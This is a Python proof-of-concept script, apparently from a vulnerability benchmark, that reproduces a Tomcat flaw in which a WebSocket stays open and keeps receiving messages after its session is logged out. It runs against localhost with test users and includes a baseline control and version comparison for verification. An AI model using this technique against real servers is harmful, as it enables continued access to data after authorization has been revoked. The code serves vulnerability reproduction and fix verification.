#!/usr/bin/env python3
"""Manual reproduction of Apache Tomcat CVE-2026-73180 (WebSocket not closed on session end).

FORM (session-based) container auth: log in via j_security_check, then the WebSocket handshake
is authenticated FROM the session (cookie only) and bound to that same session - so the socket
is an authenticated session Tomcat tracks for close. Lifecycle:
  subject + control log in -> each opens a WS (cookie only) -> pre-probe -> the SUBJECT changes
  its session id (post-handshake) and logs out (session invalidated) -> admin publishes a probe
  train -> watch whether the subject's logged-out socket still receives.

Vulnerable 9.0.120: socket stays open and keeps receiving. Fixed 9.0.121: closed on session end.
Credentials come from REVOBENCH_PW_<USER>; never printed.
"""

import argparse
import asyncio
import os
import time

import httpx
from websockets.asyncio.client import connect
from websockets.exceptions import ConnectionClosed

BASE = "http://localhost:8080/app"
WS = "ws://localhost:8080/app/stream"
PROBES = 10
INTERVAL_S = 1.0
TIMEOUT_S = 2.0
NS = 1_000_000_000


def now() -> int:
    return time.perf_counter_ns()


def password_for(user: str) -> str:
    v = os.environ.get("REVOBENCH_PW_" + user.upper())
    if not v:
        raise SystemExit(f"set REVOBENCH_PW_{user.upper()}")
    return v


class Socket:
    def __init__(self, name: str) -> None:
        self.name = name
        self.ws = None
        self.seen: dict[str, int] = {}
        self.diag: str | None = None
        self.closed = False
        self.closed_t_ns: int | None = None
        self._task: asyncio.Task | None = None

    async def open(self, jsessionid: str) -> None:
        self.ws = await connect(WS, open_timeout=10,
                                additional_headers=[("Cookie", f"JSESSIONID={jsessionid}")])
        self._task = asyncio.create_task(self._read())

    async def _read(self) -> None:
        try:
            async for raw in self.ws:
                text = raw if isinstance(raw, str) else raw.decode()
                if text.startswith("DIAG "):
                    self.diag = text
                else:
                    self.seen[text] = now()
        except ConnectionClosed:
            pass
        except Exception:
            pass
        finally:
            self.closed = True
            self.closed_t_ns = now()

    async def close(self) -> None:
        if self._task:
            self._task.cancel()
        if self.ws:
            try:
                await self.ws.close()
            except Exception:
                pass


async def wait_seen(sock: Socket, body: str, timeout_s: float) -> bool:
    deadline = now() + int(timeout_s * NS)
    while now() < deadline:
        if body in sock.seen:
            return True
        await asyncio.sleep(0.05)
    return False


async def form_login(user: str) -> tuple[httpx.AsyncClient, str]:
    """FORM login via j_security_check; returns the client (carrying the authed session) + JSESSIONID."""
    client = httpx.AsyncClient(base_url=BASE, timeout=10, trust_env=False, follow_redirects=True)
    await client.get("/whoami")  # establishes a session (redirects to login.html)
    await client.post("/j_security_check",
                      data={"j_username": user, "j_password": password_for(user)})
    me = await client.get("/whoami")
    if me.status_code != 200:
        raise SystemExit(f"{user} FORM login failed: {me.status_code}")
    return client, client.cookies["JSESSIONID"]


async def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--label", default="tomcat")
    ap.add_argument("--no-change-session", action="store_true",
                    help="baseline control: skip changeSessionId (socket should close on BOTH versions)")
    args = ap.parse_args()

    admin = httpx.AsyncClient(base_url=BASE, timeout=10, trust_env=False)  # /publish is open
    subj = ctrl = None
    ws_subj = Socket("subject")
    ws_ctrl = Socket("control")
    try:
        subj, subj_sid = await form_login("rahul")
        ctrl, ctrl_sid = await form_login("anita")
        await ws_subj.open(subj_sid)
        await ws_ctrl.open(ctrl_sid)
        await asyncio.sleep(0.5)
        print(f"subject WS {ws_subj.diag}")  # confirms principal + bound session id
        print(f"subject login session JSESSIONID={subj_sid}")

        (await admin.post("/publish", params={"body": "pre:warmup"})).raise_for_status()
        pre_s = await wait_seen(ws_subj, "pre:warmup", 3)
        pre_c = await wait_seen(ws_ctrl, "pre:warmup", 3)
        print(f"pre-probe  subject={pre_s}  control={pre_c}")
        if not (pre_s and pre_c):
            print("pre-probe failed; aborting")
            return 1

        before = (await subj.get("/whoami")).status_code
        print(f"subject /whoami before = {before} (expect 200)")

        if args.no_change_session:
            print("change-session SKIPPED (baseline control)")
        else:
            chg = await subj.post("/change-session")
            print(f"change-session -> {chg.status_code}")
        await subj.post("/logout")
        t_ack = now()
        # FORM serves the login PAGE (200) for denied requests, so check the body, not the code.
        r = await subj.get("/whoami")
        denied = ("j_security_check" in r.text) or r.status_code in (401, 403)
        print(f"subject /whoami after logout: status={r.status_code} denied={denied} (expect denied)")

        rows = []
        for k in range(PROBES):
            target = t_ack + int(k * INTERVAL_S * NS)
            delay = (target - now()) / NS
            if delay > 0:
                await asyncio.sleep(delay)
            body = f"probe:{k}:n{k}"
            subj_open = not ws_subj.closed
            (await admin.post("/publish", params={"body": body})).raise_for_status()
            rows.append((k, (now() - t_ack) / NS, body, subj_open))
        await asyncio.sleep(TIMEOUT_S)

        print(f"\n== {args.label} ==")
        print(f"{'k':>2}  {'t+s':>5}  {'subject_got':>11}  {'control_got':>11}  {'subj_open':>9}")
        leaked = 0
        for k, secs, body, subj_open in rows:
            sg = body in ws_subj.seen
            cg = body in ws_ctrl.seen
            leaked += sg
            print(f"{k:>2}  {secs:>5.1f}  {str(sg):>11}  {str(cg):>11}  {str(subj_open):>9}")
        if ws_subj.closed and ws_subj.closed_t_ns is not None:
            print(f"subject socket closed at t+{(ws_subj.closed_t_ns - t_ack)/NS:.2f}s")
        else:
            print("subject socket still open at end")
        print(f"probes to the logged-out subject socket: {leaked}/{PROBES}")
        print("=> VULNERABLE (socket outlived the session)" if leaked
              else "=> fixed/not-reproduced (socket closed on session end)")
    finally:
        await ws_subj.close(); await ws_ctrl.close()
        await admin.aclose()
        if subj: await subj.aclose()
        if ctrl: await ctrl.aclose()
    return 0


if __name__ == "__main__":
    import sys
    sys.exit(asyncio.run(main()))
